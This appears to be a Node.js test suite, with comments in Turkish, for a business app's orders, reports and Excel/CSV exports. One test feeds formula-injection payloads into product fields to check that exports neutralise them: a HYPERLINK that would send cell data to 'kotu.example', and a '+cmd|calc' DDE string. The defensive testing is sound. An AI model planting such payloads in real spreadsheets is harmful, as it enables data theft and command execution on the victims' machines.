// Excel sistemi — 3. aşama: siparişler, raporlar (backend hesapları), biçimli Excel / CSV dışa aktarma,
// dosya doğruluğu (yeniden okuyup karşılaştırma), formül enjeksiyonu, şablon, içe-dışa aktarma döngüsü, firma izolasyonu.
import { test, describe, before, after } from 'node:test';
import assert from 'node:assert/strict';
import ExcelJS from 'exceljs';

const { createApp } = await import('../src/app.js');
const { createTestDb } = await import('./helpers/db.js');
const { loadConfig } = await import('../src/config.js');
const { createEmailService } = await import('../src/email/service.js');
const { createMemoryProvider } = await import('../src/email/providers.js');
const { computeReport, isLowStock } = await import('../src/spreadsheet/reports.js');
const { renderWorkbook, verifyWorkbook, HEADER_ROW } = await import('../src/spreadsheet/workbook.js');
const { autoMap } = await import('../src/spreadsheet/mapping.js');

const NOW = new Date('2026-11-25T10:00:00Z');
let testDb;
let db;
let server;
let base;

before(async () => {
  testDb = await createTestDb();
  db = testDb.db;
  const config = loadConfig({ NODE_ENV: 'test', APP_URL: 'http://app.test' }, process.cwd());
  const email = createEmailService({ provider: createMemoryProvider(), from: 'T <t@example.test>', appUrl: 'http://app.test', appName: 'EasyHustle' });
  const app = createApp({ db, email, config, limits: { auth: 1000, imports: 1000, exports: 1000 }, mailDeps: { agent: null, sync: async () => ({}), now: () => NOW } });
  server = await new Promise((r) => {
    const s = app.listen(0, () => r(s));
  });
  base = `http://127.0.0.1:${server.address().port}`;
});
after(async () => {
  await new Promise((r) => server?.close(r));
  await testDb?.cleanup();
});

let seq = 0;
async function company(name = 'Anadolu Havlu A.Ş.') {
  let cookie = '';
  const c = async (p, { method = 'GET', body, raw, fileName, binary = false } = {}) => {
    const headers = { ...(cookie ? { Cookie: cookie } : {}) };
    let payload;
    if (raw) {
      headers['Content-Type'] = 'application/octet-stream';
      headers['X-File-Name'] = encodeURIComponent(fileName);
      payload = raw;
    } else if (body !== undefined) {
      headers['Content-Type'] = 'application/json';
      payload = JSON.stringify(body);
    }
    const res = await fetch(base + p, { method, headers, body: payload });
    const set = res.headers.getSetCookie().find((x) => x.startsWith('ita_session='));
    if (set) cookie = set.split(';')[0];
    if (binary && res.ok) return { status: res.status, headers: res.headers, buf: Buffer.from(await res.arrayBuffer()) };
    const t = await res.text();
    let data = null;
    try {
      data = t ? JSON.parse(t) : null;
    } catch {
      data = t;
    }
    return { status: res.status, data, headers: res.headers };
  };
  const reg = await c('/api/auth/register', { method: 'POST', body: { name: 'Ayşe', email: `exp${++seq}@ornek.com`, password: 'guclu-sifre-2026' } });
  assert.equal(reg.status, 201);
  const { company: co } = (await c('/api/companies/current')).data;
  const path = `/api/companies/${co.id}`;
  await c(`${path}/profile`, { method: 'PUT', body: { name } });
  const product = async (body) => (await c(`${path}/products`, { method: 'POST', body })).data.product;
  const order = (body) => c(`${path}/orders`, { method: 'POST', body });
  const download = (type, query = '') => c(`${path}/exports/${type}${query}`, { binary: true });
  return { c, id: co.id, userId: reg.data.user.id, path, product, order, download };
}

async function readXlsx(buf) {
  const wb = new ExcelJS.Workbook();
  await wb.xlsx.load(buf);
  return wb;
}
const val = (cell) => (cell.value && typeof cell.value === 'object' && 'formula' in cell.value ? cell.value.result : cell.value);
/** Bir sayfanın başlık sırasına göre veri satırları (toplam satırları hariç) */
function sheetRows(ws) {
  const headers = ws.getRow(HEADER_ROW).values.slice(1);
  const rows = [];
  for (let r = HEADER_ROW + 1; r <= ws.rowCount; r++) {
    const first = ws.getCell(r, 1).value;
    if (first === null || first === undefined || (typeof first === 'string' && first.startsWith('Toplam ('))) break;
    rows.push(Object.fromEntries(headers.map((h, i) => [h, val(ws.getCell(r, i + 1))])));
  }
  return { headers, rows };
}
function totalsRows(ws) {
  const out = {};
  ws.eachRow((row, n) => {
    const v = row.getCell(1).value;
    if (typeof v === 'string' && v.startsWith('Toplam (')) out[v.slice(8, -1)] = { row: n, cells: row };
  });
  return out;
}

describe('siparişler', () => {
  test('elle sipariş: tutarlar backend hesaplar (kuruş yuvarlaması); ürün bilgisi üründen; numara SO-YYYY-0001', async () => {
    const A = await company();
    const p = await A.product({ name: 'Banyo havlusu', sku: 'HVL-001', unit: 'adet', unitPrice: 3.85, currency: 'USD' });
    const r = await A.order({ orderDate: '2026-11-20', customerCompany: 'Bakü Home MMC', currency: 'usd', lines: [{ productId: p.id, quantity: 3, unitPrice: 3.85 }, { name: 'Numune', quantity: 3, unitPrice: 0.1 }] });
    assert.equal(r.status, 201, JSON.stringify(r.data));
    const o = r.data.order;
    assert.equal(o.number, 'SO-2026-0001');
    assert.equal(o.currency, 'USD');
    assert.equal(o.total, 11.85, '11.55 + 0.30 (0.1 × 3 kayan nokta hatası olmadan)');
    assert.deepEqual(o.lines.map((l) => [l.name, l.sku, l.unit, l.total]), [['Banyo havlusu', 'HVL-001', 'adet', 11.55], ['Numune', null, null, 0.3]]);
    assert.equal((await A.order({ orderDate: '2026-11-21', currency: 'USD', lines: [{ name: 'X', quantity: 1, unitPrice: 1 }] })).data.order.number, 'SO-2026-0002');
  });

  test('geçersiz sipariş: negatif / sıfır miktar, negatif fiyat, kalem yok, yanlış tarih / para birimi, başka firmanın ürünü', async () => {
    const A = await company();
    const B = await company('Ege Ambalaj');
    const bp = await B.product({ name: 'Koli' });
    const bad = async (body) => (await A.order({ orderDate: '2026-11-20', currency: 'USD', lines: [{ name: 'X', quantity: 1, unitPrice: 1 }], ...body })).status;
    assert.equal(await bad({ lines: [{ name: 'X', quantity: 0, unitPrice: 1 }] }), 400);
    assert.equal(await bad({ lines: [{ name: 'X', quantity: -2, unitPrice: 1 }] }), 400);
    assert.equal(await bad({ lines: [{ name: 'X', quantity: 1, unitPrice: -1 }] }), 400);
    assert.equal(await bad({ lines: [] }), 400);
    assert.equal(await bad({ orderDate: '2026-13-40' }), 400);
    assert.equal(await bad({ currency: 'DOLAR' }), 400);
    const cross = await A.order({ orderDate: '2026-11-20', currency: 'USD', lines: [{ productId: bp.id, quantity: 1, unitPrice: 1 }] });
    assert.equal(cross.status, 400);
    assert.match(JSON.stringify(cross.data.fields), /Ürün bulunamadı/);
    assert.equal((await A.c(`${A.path}/orders`)).data.orders.length, 0);
  });

  test('proformadan sipariş: tutar doğrulanır, proforma başına bir sipariş, iptal edilmiş proforma reddedilir', async () => {
    const A = await company();
    const data = { buyer: { name: 'Bakü Home MMC', contact: 'Mehmet', email: 'm@baku.test', country: 'Azerbaycan' }, lines: [{ description: 'Banyo havlusu (HVL-001)', quantity: 2000, unit: 'adet', unitPrice: 3.85, total: 7700 }], freight: { amount: 450, label: 'Navlun / Freight (CIF)' }, grandTotal: 8150 };
    const pf = await db.proforma.create({ data: { companyId: A.id, number: 'PI-2026-0001', status: 'sent', currency: 'USD', total: '8150', data, pdf: Buffer.from('%PDF-') } });
    const r = await A.c(`${A.path}/orders/from-proforma/${pf.id}`, { method: 'POST' });
    assert.equal(r.status, 201, JSON.stringify(r.data));
    assert.equal(r.data.order.total, 8150);
    assert.equal(r.data.order.source, 'proforma');
    assert.equal(r.data.order.lines.length, 2);
    assert.equal((await A.c(`${A.path}/orders/from-proforma/${pf.id}`, { method: 'POST' })).status, 409);
    const bad = await db.proforma.create({ data: { companyId: A.id, number: 'PI-2026-0002', status: 'sent', currency: 'USD', total: '999', data: { ...data, grandTotal: 999 }, pdf: Buffer.from('%PDF-') } });
    const mismatch = await A.c(`${A.path}/orders/from-proforma/${bad.id}`, { method: 'POST' });
    assert.equal(mismatch.status, 409);
    assert.match(mismatch.data.error, /toplamı doğrulanamadı/);
    const voided = await db.proforma.create({ data: { companyId: A.id, number: 'PI-2026-0003', status: 'void', currency: 'USD', total: '8150', data, pdf: Buffer.from('%PDF-') } });
    assert.equal((await A.c(`${A.path}/orders/from-proforma/${voided.id}`, { method: 'POST' })).status, 409);
    const B = await company('Başka firma');
    assert.equal((await B.c(`${B.path}/orders/from-proforma/${pf.id}`, { method: 'POST' })).status, 404);
    assert.equal((await A.c(`${A.path}/orders`)).data.orders.length, 1);
  });

  test('iptal, firma izolasyonu ve yetki', async () => {
    const A = await company();
    const B = await company('Ege Ambalaj');
    const o = (await A.order({ orderDate: '2026-11-20', currency: 'USD', lines: [{ name: 'X', quantity: 1, unitPrice: 5 }] })).data.order;
    assert.equal((await B.c(`${A.path}/orders`)).status, 404);
    assert.equal((await B.c(`${B.path}/orders/${o.id}/cancel`, { method: 'POST', body: {} })).status, 404);
    assert.equal((await A.c(`${A.path}/orders/${o.id}/cancel`, { method: 'POST', body: {} })).status, 200);
    assert.equal((await A.c(`${A.path}/orders/${o.id}/cancel`, { method: 'POST', body: {} })).status, 409);
    await db.companyMember.create({ data: { companyId: A.id, userId: B.userId, role: 'member' } });
    assert.equal((await B.c(`${A.path}/orders`)).status, 200);
    assert.equal((await B.c(`${A.path}/orders`, { method: 'POST', body: { orderDate: '2026-11-20', currency: 'USD', lines: [{ name: 'X', quantity: 1, unitPrice: 1 }] } })).status, 403);
  });
});

describe('dışa aktarma doğruluğu', () => {
  test('envanter raporu: değerler, satır formülü (stok × fiyat), para birimine göre SUMIFS toplamları, biçimler, düşük stok', async () => {
    const A = await company();
    await A.product({ name: 'Banyo havlusu', sku: 'HVL-001', unit: 'adet', unitPrice: 3.85, currency: 'USD', stockQuantity: 3000, minOrderQty: 500 });
    await A.product({ name: 'Bornoz', sku: 'BRN-001', unit: 'adet', unitPrice: 12.5, currency: 'USD', stockQuantity: 100, minOrderQty: 200 });
    await A.product({ name: 'Koli', sku: 'KOL-1', unit: 'adet', unitPrice: 0.62, currency: 'EUR', stockQuantity: 50000 });
    await A.product({ name: 'Stoksuz', sku: 'S-0', unitPrice: 1, currency: 'EUR' });
    await A.product({ name: 'Pasif', sku: 'P-0', unitPrice: 99, currency: 'USD', stockQuantity: 1000, isActive: false });

    const res = await A.download('inventory');
    assert.equal(res.status, 200);
    assert.match(res.headers.get('content-type'), /spreadsheetml/);
    assert.match(res.headers.get('content-disposition'), /attachment; filename="EasyHustle-Envanter raporu-2026-11-25\.xlsx"/);
    const ws = (await readXlsx(res.buf)).getWorksheet('Envanter');
    assert.match(ws.getCell(1, 1).value, /Envanter raporu — Anadolu Havlu A\.Ş\./);
    const { headers, rows } = sheetRows(ws);
    assert.deepEqual(headers.slice(0, 7), ['Ürün adı', 'SKU / ürün kodu', 'Birim', 'Stok', 'Birim fiyat', 'Para birimi', 'Envanter değeri']);
    assert.deepEqual(rows.map((r) => r['SKU / ürün kodu']), ['HVL-001', 'BRN-001', 'KOL-1', 'S-0'], 'pasif ürün yok; ada göre sıralı');
    const byName = Object.fromEntries(rows.map((r) => [r['SKU / ürün kodu'], r]));
    assert.equal(byName['HVL-001']['Envanter değeri'], 11550);
    assert.equal(byName['BRN-001']['Envanter değeri'], 1250);
    assert.equal(byName['KOL-1']['Envanter değeri'], 31000);
    assert.equal(byName['S-0']['Envanter değeri'], null, 'stok bilinmiyorsa değer yok');
    assert.equal(byName['BRN-001']['Stok durumu'], 'Düşük', 'minimum siparişin altında');
    assert.equal(byName['HVL-001']['Stok durumu'], null);
    const valueCell = ws.getCell(HEADER_ROW + 1, 7).value;
    assert.equal(valueCell.formula, `D${HEADER_ROW + 1}*E${HEADER_ROW + 1}`);
    assert.equal(ws.getCell(HEADER_ROW + 1, 5).numFmt, '#,##0.00 "USD"');
    const totals = totalsRows(ws);
    assert.deepEqual(Object.keys(totals).sort(), ['EUR', 'USD']);
    const usd = totals.USD.cells.getCell(7).value;
    assert.equal(usd.result, 12800);
    assert.match(usd.formula, /^SUMIFS\(G5:G8,F5:F8,"USD"\)$/);
    assert.equal(totals.EUR.cells.getCell(7).value.result, 31000);
    assert.equal(totals.EUR.cells.getCell(7).numFmt, '#,##0.00 "EUR"');
    assert.ok(ws.autoFilter, 'filtre açık');

    const json = await A.c(`${A.path}/exports/inventory?format=json`);
    assert.deepEqual(json.data.report.summary.inventoryValue, { USD: 12800, EUR: 31000 });
    assert.equal(json.data.report.summary.lowStock, 1);
    const low = await A.c(`${A.path}/exports/lowStock?format=json&threshold=100`);
    assert.deepEqual(low.data.report.sheets[0].rows.map((r) => r.sku), ['BRN-001']);
  });

  test('dosya doğrulaması: backend değeriyle uyuşmayan hücre veya toplam tespit edilir', async () => {
    const A = await company();
    await A.product({ name: 'A', sku: 'A-1', unitPrice: 2.5, currency: 'USD', stockQuantity: 4 });
    await A.product({ name: 'B', sku: 'B-1', unitPrice: 1.1, currency: 'USD', stockQuantity: 3 });
    const report = await computeReport(db, A.id, 'inventory', {}, { now: NOW });
    const buf = await renderWorkbook(report);
    assert.equal(await verifyWorkbook(buf, report), true);
    // Dosyada bir hücre değiştirilirse
    const wb = await readXlsx(buf);
    wb.getWorksheet('Envanter').getCell(HEADER_ROW + 1, 4).value = 5;
    await assert.rejects(verifyWorkbook(Buffer.from(await wb.xlsx.writeBuffer()), report), /doğrulaması başarısız/);
    // Backend değeri formül girdileriyle tutarsızsa (ör. hatalı hesap) dosya teslim edilmez
    const broken = structuredClone(report);
    broken.sheets[0].rows[0].value = 999;
    await assert.rejects(verifyWorkbook(await renderWorkbook(broken), broken), /formül sonucu backend hesabıyla uyuşmuyor/);
    // Toplam satırı değiştirilirse
    const wb2 = await readXlsx(buf);
    const ws2 = wb2.getWorksheet('Envanter');
    const t = totalsRows(ws2).USD.row;
    ws2.getCell(t, 7).value = { formula: ws2.getCell(t, 7).value.formula, result: 1 };
    await assert.rejects(verifyWorkbook(Buffer.from(await wb2.xlsx.writeBuffer()), report), /toplamı doğrulanamadı/);
  });

  test('aylık satış: iptal edilenler hariç, para birimine göre aylar, önceki aya göre değişim', async () => {
    const A = await company();
    const o = (date, cur, qty, price) => A.order({ orderDate: date, currency: cur, lines: [{ name: 'X', quantity: qty, unitPrice: price }] });
    await o('2026-09-10', 'USD', 10, 100); // 1000
    await o('2026-10-05', 'USD', 10, 120); // 1200
    await o('2026-10-20', 'USD', 1, 300); // +300 → 1500
    await o('2026-11-02', 'USD', 6, 125); // 750
    await o('2026-11-03', 'EUR', 2, 49.99); // 99.98
    const cancelled = (await o('2026-11-04', 'USD', 1000, 1000)).data.order;
    await A.c(`${A.path}/orders/${cancelled.id}/cancel`, { method: 'POST', body: {} });
    const r = await A.c(`${A.path}/exports/monthlySales?format=json&from=2026-09&to=2026-11`);
    assert.equal(r.status, 200, JSON.stringify(r.data));
    const rows = r.data.report.sheets[0].rows;
    const usd = rows.filter((x) => x.currency === 'USD').map((x) => [x.month, x.orders, x.total, x.change]);
    assert.deepEqual(usd, [['2026-09', 1, 1000, null], ['2026-10', 2, 1500, 0.5], ['2026-11', 1, 750, -0.5]]);
    assert.deepEqual(rows.filter((x) => x.currency === 'EUR').map((x) => x.total), [0, 0, 99.98]);
    assert.deepEqual(r.data.report.summary.totals, { USD: 3250, EUR: 99.98 });
    const x = await A.download('monthlySales', '?from=2026-09&to=2026-11');
    const ws = (await readXlsx(x.buf)).getWorksheet('Aylık satış');
    assert.equal(ws.getCell(HEADER_ROW + 2, 5).numFmt, '0.0%');
    assert.equal(totalsRows(ws).USD.cells.getCell(4).value.result, 3250);
    assert.equal(totalsRows(ws).USD.cells.getCell(3).value.result, 4, 'sipariş sayısı toplamı');
  });

  test('sipariş raporu ve işletme özeti', async () => {
    const A = await company();
    await A.product({ name: 'Havlu', sku: 'H', unitPrice: 2, currency: 'USD', stockQuantity: 10 });
    await A.order({ orderDate: '2026-03-01', customerCompany: 'Bakü Home', currency: 'USD', lines: [{ name: 'Havlu', sku: 'H', quantity: 100, unitPrice: 2 }, { name: 'Bornoz', quantity: 3, unitPrice: 10.05 }] });
    await A.order({ orderDate: '2026-04-01', customerCompany: 'Tiflis Tekstil', currency: 'USD', status: 'delivered', lines: [{ name: 'Havlu', quantity: 1, unitPrice: 2 }] });
    await A.order({ orderDate: '2025-12-31', customerCompany: 'Eski Yıl', currency: 'USD', lines: [{ name: 'Havlu', quantity: 1, unitPrice: 1000 }] });
    const rep = (await A.c(`${A.path}/exports/orders?format=json&customer=bakü`)).data.report;
    assert.equal(rep.summary.orders, 1);
    assert.deepEqual(rep.summary.totals, { USD: 230.15 });
    const x = await A.download('orders', '?from=2026-01-01&to=2026-12-31');
    const wb = await readXlsx(x.buf);
    assert.deepEqual(sheetRows(wb.getWorksheet('Siparişler')).rows.map((r) => r.Toplam), [230.15, 2]);
    const lines = wb.getWorksheet('Kalemler');
    assert.equal(lines.getCell(HEADER_ROW + 2, 9).value.result, 30.15);
    assert.ok(lines.getCell(HEADER_ROW + 2, 2).value instanceof Date);
    const sum = (await A.c(`${A.path}/exports/businessSummary?format=json`)).data.report.summary;
    assert.deepEqual(sum.sales, { USD: 232.15 }, '2026 yılı (2025 hariç)');
    assert.deepEqual(sum.openOrders, { USD: 230.15 }, 'teslim edilen hariç');
    assert.deepEqual(sum.inventoryValue, { USD: 20 });
  });

  test('formül enjeksiyonu: metin hücreleri XLSX ve CSV dışa aktarımda çalıştırılamaz', async () => {
    const A = await company();
    await A.product({ name: '=HYPERLINK("http://kotu.example?d="&B2,"tıkla")', sku: '+cmd|calc', description: '@SUM(1)', unitPrice: 1, currency: 'USD', stockQuantity: -0 });
    const ws = (await readXlsx((await A.download('products')).buf)).getWorksheet('Ürünler');
    const row = ws.getRow(HEADER_ROW + 1);
    assert.equal(row.getCell(1).value, `'=HYPERLINK("http://kotu.example?d="&B2,"tıkla")`);
    assert.equal(typeof row.getCell(1).value, 'string', 'formül değil, metin');
    assert.equal(row.getCell(2).value, "'+cmd|calc");
    assert.equal(row.getCell(3).value, "'@SUM(1)");
    const csv = await A.download('products', '?format=csv');
    const text = csv.buf.toString('utf8');
    assert.equal(text.charCodeAt(0), 0xfeff, 'Excel için UTF-8 BOM');
    assert.match(text, /"'=HYPERLINK\(""http:\/\/kotu\.example\?d=""&B2,""tıkla""\)"/);
    assert.match(text, /'\+cmd\|calc/);
  });

  test('döngü: ürün listesi dışa aktarılıp aynen içe aktarılırsa hiçbir şey değişmez', async () => {
    const A = await company();
    await A.product({ name: 'Banyo havlusu', sku: 'HVL-001', unit: 'adet', unitPrice: 3.85, currency: 'USD', stockQuantity: 3000, productionCapacity: 2000, leadTimeDays: 20, dimensions: '70 x 140 cm', packaging: '24 adet / koli', minOrderQty: 500 });
    await A.product({ name: '=1+1', sku: 'INJ', unitPrice: 1, currency: 'EUR' });
    await A.product({ name: 'Pasif ürün', sku: 'PAS', isActive: false });
    const buf = (await A.download('products')).buf;
    const job = (await A.c(`${A.path}/imports`, { method: 'POST', raw: buf, fileName: 'export.xlsx' })).data.import;
    assert.deepEqual(job.totals, { rows: 3, valid: 3, invalid: 0, create: 0, update: 0, unchanged: 3 }, JSON.stringify(job.issues));
  });

  test('şablon: başlıklar otomatik eşlenir, örnek satır içe aktarılabilir', async () => {
    const A = await company();
    const t = await A.c(`${A.path}/templates/products`, { binary: true });
    assert.equal(t.status, 200);
    const wb = await readXlsx(t.buf);
    const headers = wb.getWorksheet('Ürünler').getRow(1).values.slice(1);
    const { mapping } = autoMap(headers);
    assert.equal(Object.values(mapping).filter(Boolean).length, headers.length, 'her sütun bir alana eşlenir');
    assert.ok(wb.getWorksheet('Açıklamalar'));
    const job = (await A.c(`${A.path}/imports`, { method: 'POST', raw: t.buf, fileName: 'sablon.xlsx' })).data.import;
    assert.deepEqual(job.totals, { rows: 1, valid: 1, invalid: 0, create: 1, update: 0, unchanged: 0 });
  });

  test('firma izolasyonu: başka firma dışa aktaramaz; her firmanın raporu yalnızca kendi verisi', async () => {
    const A = await company('Firma A');
    const B = await company('Firma B');
    await A.product({ name: 'A ürünü', sku: 'GIZLI-A', unitPrice: 1, currency: 'USD', stockQuantity: 1 });
    await B.product({ name: 'B ürünü', sku: 'B-1', unitPrice: 1, currency: 'USD', stockQuantity: 1 });
    for (const p of ['exports/inventory', 'exports/products?format=csv', 'exports', 'templates/products', 'orders']) assert.equal((await B.c(`${A.path}/${p}`)).status, 404, p);
    const text = (await B.download('products', '?format=csv')).buf.toString('utf8');
    assert.ok(!text.includes('GIZLI-A'));
    assert.ok(text.includes('B-1'));
    assert.ok((await db.auditLog.count({ where: { companyId: B.id, action: 'export.download' } })) >= 1);
  });

  test('geçersiz istekler: bilinmeyen rapor, geçersiz parametre', async () => {
    const A = await company();
    assert.equal((await A.c(`${A.path}/exports/kasa_raporu`)).status, 404);
    assert.equal((await A.c(`${A.path}/exports/monthlySales?from=2026-13`)).status, 400);
    assert.equal((await A.c(`${A.path}/exports/monthlySales?from=2026-11&to=2026-09`)).status, 400);
    assert.equal((await A.c(`${A.path}/exports/orders?from=dün`)).status, 400);
    assert.equal((await A.c(`${A.path}/exports/lowStock?threshold=-1`)).status, 400);
    assert.equal((await A.c(`${A.path}/exports`)).data.reports.length, 8);
  });

  test('büyük dışa aktarma: 3.000 ürünlük envanter raporu üretilir ve doğrulanır', async () => {
    const A = await company();
    await db.product.createMany({ data: Array.from({ length: 3000 }, (_, i) => ({ companyId: A.id, name: `Ürün ${String(i).padStart(4, '0')}`, sku: `B-${i}`, skuKey: `B-${i}`, unitPrice: String(1 + (i % 97) / 100), currency: i % 2 ? 'USD' : 'EUR', stockQuantity: String(i) })) });
    const t0 = Date.now();
    const res = await A.download('inventory');
    assert.equal(res.status, 200);
    const json = (await A.c(`${A.path}/exports/inventory?format=json`)).data.report;
    const ws = (await readXlsx(res.buf)).getWorksheet('Envanter');
    const totals = totalsRows(ws);
    assert.equal(totals.USD.cells.getCell(7).value.result, json.summary.inventoryValue.USD);
    assert.equal(totals.EUR.cells.getCell(7).value.result, json.summary.inventoryValue.EUR);
    // Elle bağımsız hesap
    let usd = 0;
    for (let i = 1; i < 3000; i += 2) usd += Math.round(i * (1 + (i % 97) / 100) * 100) / 100;
    assert.equal(json.summary.inventoryValue.USD, Math.round(usd * 100) / 100);
    assert.ok(Date.now() - t0 < 60_000, `süre ${Date.now() - t0} ms`);
  });

  test('düşük stok kuralı', () => {
    assert.equal(isLowStock({ stockQuantity: null, minOrderQty: 10 }), false, 'bilinmeyen stok düşük sayılmaz');
    assert.equal(isLowStock({ stockQuantity: 0, minOrderQty: null }), true);
    assert.equal(isLowStock({ stockQuantity: 5, minOrderQty: 10 }), true);
    assert.equal(isLowStock({ stockQuantity: 50, minOrderQty: 10 }, 50), true);
    assert.equal(isLowStock({ stockQuantity: 51, minOrderQty: 10 }, 50), false);
  });
});
